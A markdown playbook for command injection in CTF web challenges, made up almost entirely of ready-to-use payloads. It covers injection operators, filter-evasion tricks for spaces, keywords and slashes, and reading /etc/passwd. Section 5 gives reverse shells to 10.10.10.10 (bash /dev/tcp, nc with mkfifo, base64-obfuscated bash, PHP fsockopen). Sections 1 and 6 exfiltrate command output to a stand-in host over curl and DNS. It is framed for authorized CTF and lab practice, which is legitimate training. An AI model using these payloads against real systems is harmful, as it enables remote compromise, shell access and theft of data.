# Linux Command Injection Playbook

A step-by-step playbook for command injection in CTF web challenges. Work top
to bottom: confirm injection, identify the filter, then pick the matching
bypass. Each section says what to try and when it applies.

Only use this on targets you are authorized to test (CTFs, labs, your own apps).

Further reading: [PayloadsAllTheThings: Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md)
and [HackTricks: Bypass Linux Restrictions](https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html).
To turn execution into a shell, see the [reverse shell playbook](reverse-shells.md).

---

## 0. Spot the candidate

Look for any input that could reach a shell: a host/IP to ping, a filename to
convert or archive, a DNS lookup, a git/curl wrapper, an "export" or "backup"
feature. If source is provided, grep for the sinks: `system`, `exec`, `popen`,
`shell_exec`, `passthru`, `proc_open`, `os.system`, `subprocess` with
`shell=True`, `child_process.exec`, backticks, `Runtime.exec`.

## 1. Confirm injection

Add a shell operator and a command whose effect you can see. Start with the
ones that don't depend on the first command succeeding.

```bash
8.8.8.8; id
8.8.8.8 | id
8.8.8.8 && id
8.8.8.8 || id        # fires only if the first part fails
$(id)                # command substitution, no separator needed
`id`
8.8.8.8%0aid         # URL-encoded newline, in an HTTP parameter
```

| Operator | Behaviour |
|---|---|
| `;` | run the next command regardless |
| `\|` | pipe the first command's output into the next |
| `&&` | run the next only if the first succeeds |
| `\|\|` | run the next only if the first fails |
| `` ` `` / `$( )` | substitute a command's output inline |
| `%0a` (newline) | end the current command, start a new one |

No output returned? Confirm blind with a time delay (`; sleep 5`) or an
out-of-band callback (`; curl http://you/$(id|base64)`), then jump to
[section 6](#6-blind-no-output-returned).

## 2. Spaces are filtered

```bash
cat${IFS}/etc/passwd       # IFS is the field separator; ${IFS} is the most reliable
cat${IFS%??}/etc/passwd    # when the literal {IFS} is also filtered
X=$'\x20';cat${X}/etc/passwd
cat</etc/passwd            # < reads the file, no space needed
{cat,/etc/passwd}          # brace expansion splits into separate arguments
```

Prefer `${IFS}` over `$IFS` so the parser knows where the variable name ends.

## 3. A keyword or command name is blocked

Break up the word so the filter's string match fails but the shell still
resolves it:

```bash
/bin/c?t /fl*          # globs: ? is one char, * is any run
/???/c?t /????         # spell the whole path with no letters at all
"w"h"o"a"m"i           # empty quotes vanish after parsing
ec''ho test            # same, with single quotes
w\h\o\a\m\i            # backslashes are dropped
cat$u /etc$u/passwd    # an unset variable expands to nothing
$(rev<<<'ftg/ tac')    # reverse a string the filter won't recognise
echo${IFS}d2hvYW1p|base64${IFS}-d|bash   # decode the real command at runtime
```

Wildcards are usually the quickest win: `/bin/c?t /fl*` matches `/bin/cat` and
`/flag.txt` without ever typing `cat` or `flag`.

## 4. Slashes or other characters are filtered

```bash
cat $(echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64")   # /etc/passwd from hex
cat ${HOME:0:1}etc${HOME:0:1}passwd                             # ${HOME:0:1} is "/"
IFS=/;X=($(echo etc passwd));cat /${X[0]}/${X[1]}               # rebuild the path
echo whoami|$0                                                  # $0 is the current shell
```

`${PATH:0:1}` and `${HOME:0:1}` both give `/` without a literal slash. `$0`
re-invokes the shell when `sh` and `bash` are themselves blocked.

## 5. Pop a shell

Once a command runs, upgrade to an interactive shell. Full set in the
[reverse shell playbook](reverse-shells.md); the ones that fit an injection
point best:

```bash
bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.10.10 4444 >/tmp/f
# base64 so the shell keywords never appear in the payload:
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xMC4xMC80NDQ0IDA+JjE=|base64 -d|bash
php -r '$s=fsockopen("10.10.10.10",4444);exec("sh <&3 >&3 2>&3");'   # confirmed PHP context
```

## 6. Blind (no output returned)

When nothing comes back, read the answer one character at a time through a
side channel.

```bash
# timing: sleep only when the guess is right
time if [ "$(whoami|cut -c1)" = "r" ]; then sleep 5; fi
# out-of-band: exfiltrate over DNS/HTTP to a host you control
curl http://you/$(id|base64)
nslookup $(whoami).you.example.com
```

Script the loop: for each position, binary-search the character by its ASCII
value so each byte costs about 7 requests instead of ~95.

## 7. Which bypass, when

| You see | Try |
|---|---|
| no filtering | `;` or `\|` chaining, `$(...)` |
| spaces blocked | `${IFS}`, `<`, `{cmd,arg}` |
| command name blocked (`cat`, `flag`) | globs `?` `*`, quote/backslash splitting |
| slashes/characters blocked | `${HOME:0:1}`, hex via `echo -e`, `$0` |
| strong keyword matching | base64/rev/hex, decode at runtime |
| no output | timing or out-of-band (DNS/HTTP) exfiltration |

## Tools

`ffuf`/`wfuzz` to find the injectable parameter, Burp or `curl` to send
payloads, an authoritative DNS logger or `interactsh` for out-of-band
confirmation, and `commix` to automate detection and exploitation.

## Further reading

- [PayloadsAllTheThings: Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md)
- [HackTricks: Bypass Linux Restrictions](https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html)
- [GTFOBins](https://gtfobins.github.io/) for turning an allowed binary into a file read or shell
